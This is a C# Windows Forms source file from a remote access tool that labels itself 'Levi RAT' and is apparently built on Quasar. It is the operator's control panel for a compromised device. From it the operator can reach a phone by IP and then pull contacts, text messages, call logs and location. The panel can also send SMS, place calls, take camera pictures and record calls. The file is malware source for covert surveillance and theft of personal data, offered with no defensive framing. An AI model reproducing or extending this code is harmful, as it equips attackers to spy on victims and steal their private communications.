using Quasar.Common.Messages;
using Quasar.Common.Models;
using Quasar.Server.Helper;
using Quasar.Server.Messages;
using Quasar.Server.Networking;
using System;
using System.Collections.Generic;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Windows.Forms;

namespace Quasar.Server.Forms
{
    public partial class FrmPhoneControl : Form
    {
        private readonly Client _connectClient;
        private readonly PhoneHandler _phoneHandler;
        private static readonly Dictionary<Client, FrmPhoneControl> OpenedForms = new Dictionary<Client, FrmPhoneControl>();

        // Contrôles de connexion
        private System.Windows.Forms.TextBox txtPhoneIp;
        private System.Windows.Forms.TextBox txtPhonePort;
        private System.Windows.Forms.ComboBox cmbPhoneType;
        private System.Windows.Forms.Button btnConnectPhone;
        private System.Windows.Forms.Label lblPhoneIp;
        private System.Windows.Forms.Label lblPhonePort;
        private System.Windows.Forms.Label lblPhoneType;

        // Contrôles contacts
        private System.Windows.Forms.ListView lstContacts;
        private System.Windows.Forms.Button btnGetContacts;

        // Contrôles SMS
        private System.Windows.Forms.ListView lstSms;
        private System.Windows.Forms.Button btnGetSms;
        private System.Windows.Forms.TextBox txtPhoneNumber;
        private System.Windows.Forms.TextBox txtSmsMessage;
        private System.Windows.Forms.Button btnSendSms;

        // Contrôles appels
        private System.Windows.Forms.ListView lstCalls;
        private System.Windows.Forms.Button btnGetCalls;
        private System.Windows.Forms.Button btnMakeCall;

        // Contrôles localisation
        private System.Windows.Forms.Label lblLocation;
        private System.Windows.Forms.Button btnGetLocation;

        // Contrôles caméra
        private System.Windows.Forms.PictureBox picCamera;
        private System.Windows.Forms.Button btnTakePicture;
        private System.Windows.Forms.Button btnRecordCall;

        public static FrmPhoneControl CreateNewOrGetExisting(Client client)
        {
            if (OpenedForms.ContainsKey(client))
            {
                return OpenedForms[client];
            }
            FrmPhoneControl f = new FrmPhoneControl(client);
            f.Disposed += (sender, args) => OpenedForms.Remove(client);
            OpenedForms.Add(client, f);
            return f;
        }

        public FrmPhoneControl(Client client)
        {
            _connectClient = client;
            _phoneHandler = new PhoneHandler(client);
            _phoneHandler.SetPhoneForm(this);

            RegisterMessageHandler();
            InitializeComponent();
        }

        private void RegisterMessageHandler()
        {
            _connectClient.ClientState += ClientDisconnected;
            MessageHandler.Register(_phoneHandler);
        }

        private void UnregisterMessageHandler()
        {
            MessageHandler.Unregister(_phoneHandler);
            _connectClient.ClientState -= ClientDisconnected;
        }

        private void ClientDisconnected(Client client, bool connected)
        {
            if (!connected)
            {
                this.Invoke((MethodInvoker)this.Close);
            }
        }

        private void btnConnectPhone_Click(object sender, EventArgs e)
        {
            if (string.IsNullOrWhiteSpace(txtPhoneIp.Text))
            {
                MessageBox.Show("Veuillez entrer l'adresse IP du téléphone.", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                return;
            }

            int port = 5555;
            if (!string.IsNullOrWhiteSpace(txtPhonePort.Text) && !int.TryParse(txtPhonePort.Text, out port))
            {
                MessageBox.Show("Port invalide.", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                return;
            }

            _connectClient.Send(new DoPhoneConnect
            {
                PhoneIpAddress = txtPhoneIp.Text,
                PhonePort = port,
                PhoneType = cmbPhoneType.SelectedItem?.ToString() ?? "Android"
            });
        }

        private void btnGetContacts_Click(object sender, EventArgs e)
        {
            _connectClient.Send(new GetPhoneContacts());
            lstContacts.Items.Clear();
        }

        private void btnGetSms_Click(object sender, EventArgs e)
        {
            _connectClient.Send(new GetPhoneSms());
            lstSms.Items.Clear();
        }

        private void btnGetCalls_Click(object sender, EventArgs e)
        {
            _connectClient.Send(new GetPhoneCalls());
            lstCalls.Items.Clear();
        }

        private void btnGetLocation_Click(object sender, EventArgs e)
        {
            _connectClient.Send(new GetPhoneLocation());
        }

        private void btnSendSms_Click(object sender, EventArgs e)
        {
            if (string.IsNullOrWhiteSpace(txtPhoneNumber.Text) || string.IsNullOrWhiteSpace(txtSmsMessage.Text))
            {
                MessageBox.Show("Veuillez entrer un numéro et un message.", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                return;
            }

            _connectClient.Send(new DoPhoneSendSms
            {
                PhoneNumber = txtPhoneNumber.Text,
                Message = txtSmsMessage.Text
            });

            MessageBox.Show("SMS envoyé.", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Information);
        }

        private void btnMakeCall_Click(object sender, EventArgs e)
        {
            if (string.IsNullOrWhiteSpace(txtPhoneNumber.Text))
            {
                MessageBox.Show("Veuillez entrer un numéro.", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                return;
            }

            _connectClient.Send(new DoPhoneMakeCall
            {
                PhoneNumber = txtPhoneNumber.Text
            });

            MessageBox.Show("Appel initié.", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Information);
        }

        private void btnTakePicture_Click(object sender, EventArgs e)
        {
            _connectClient.Send(new DoPhoneTakePicture());
        }

        private void btnRecordCall_Click(object sender, EventArgs e)
        {
            _connectClient.Send(new DoPhoneRecordCall
            {
                StartRecording = true
            });
        }

        public void UpdateContacts(List<PhoneContact> contacts)
        {
            if (InvokeRequired)
            {
                Invoke(new Action<List<PhoneContact>>(UpdateContacts), contacts);
                return;
            }

            lstContacts.Items.Clear();
            foreach (var contact in contacts)
            {
                var item = new ListViewItem(contact.Name);
                item.SubItems.Add(contact.PhoneNumber);
                item.SubItems.Add(contact.Email);
                item.Tag = contact;
                lstContacts.Items.Add(item);
            }
        }

        public void UpdateSms(List<PhoneSms> messages)
        {
            if (InvokeRequired)
            {
                Invoke(new Action<List<PhoneSms>>(UpdateSms), messages);
                return;
            }

            lstSms.Items.Clear();
            foreach (var sms in messages)
            {
                var item = new ListViewItem(sms.Address);
                item.SubItems.Add(sms.Body);
                item.SubItems.Add(sms.Date.ToString());
                item.SubItems.Add(sms.Type == 1 ? "Reçu" : "Envoyé");
                item.Tag = sms;
                lstSms.Items.Add(item);
            }
        }

        public void UpdateCalls(List<PhoneCall> calls)
        {
            if (InvokeRequired)
            {
                Invoke(new Action<List<PhoneCall>>(UpdateCalls), calls);
                return;
            }

            lstCalls.Items.Clear();
            foreach (var call in calls)
            {
                var item = new ListViewItem(call.Number);
                item.SubItems.Add(call.Name);
                item.SubItems.Add(call.Date.ToString());
                item.SubItems.Add($"{call.Duration}s");
                item.SubItems.Add(call.Type == 1 ? "Entrant" : call.Type == 2 ? "Sortant" : "Manqué");
                item.Tag = call;
                lstCalls.Items.Add(item);
            }
        }

        public void UpdateLocation(PhoneLocation location)
        {
            if (InvokeRequired)
            {
                Invoke(new Action<PhoneLocation>(UpdateLocation), location);
                return;
            }

            lblLocation.Text = $"Latitude: {location.Latitude}, Longitude: {location.Longitude}\nAdresse: {location.Address}";
        }

        public void UpdatePicture(byte[] imageData)
        {
            if (InvokeRequired)
            {
                Invoke(new Action<byte[]>(UpdatePicture), imageData);
                return;
            }

            if (imageData != null && imageData.Length > 0)
            {
                using (var ms = new MemoryStream(imageData))
                {
                    picCamera.Image = Image.FromStream(ms);
                }
            }
        }

        private void FrmPhoneControl_FormClosing(object sender, FormClosingEventArgs e)
        {
            UnregisterMessageHandler();
        }
    }
}

